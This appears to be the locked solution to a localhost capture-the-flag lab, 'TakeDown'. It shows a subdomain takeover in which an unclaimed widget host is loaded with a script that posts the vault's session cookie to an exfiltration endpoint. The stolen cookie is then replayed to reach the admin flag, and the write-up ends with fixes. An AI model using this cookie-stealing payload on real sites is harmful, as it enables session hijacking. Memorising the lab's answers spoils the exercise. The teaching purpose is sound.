# TakeDown — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution takedown`.

Start with `bountylab start takedown`.

- Vault: `http://127.0.0.1:18104` (loads the widget)
- Widget host: `http://127.0.0.1:18105` (unclaimed)

---

## 1. `subdomain-takeover` (critical, CWE-350, 600 points)

**Root cause:** the vault loads a third-party script from a host nobody owns
anymore. Anyone can claim the content, and the script runs inside the
vault's origin - with access to its (non-HttpOnly) session cookie.

1. Claim the widget host with a cookie-stealing script:

```powershell
$payload = "fetch('http://blog:8080/api/exfil', { method: 'POST', body: document.cookie });"
curl.exe -s -X POST http://127.0.0.1:18105/api/claim -H "Content-Type: text/plain" --data-binary $payload
curl.exe -s http://127.0.0.1:18105/analytics.js
```

2. Make the admin open the vault:

```powershell
curl.exe -s -X POST http://127.0.0.1:18104/api/report
```

3. Read the captured session cookie:

```powershell
curl.exe -s http://127.0.0.1:18105/api/exfil
```

4. Use it on the vault:

```powershell
$sid = <the stolen sid>
curl.exe -s http://127.0.0.1:18104/admin/flag -H "Cookie: sid=$sid"
```

```
FLAG(subd0m41n_t4k30v3r_st34ls_s3ss10n)
```

**Fix:** remove dangling references to hosts you don't control, set
`HttpOnly` (and `SameSite`) on session cookies, and use integrity hashes
(`<script integrity="…">`) for third-party scripts.
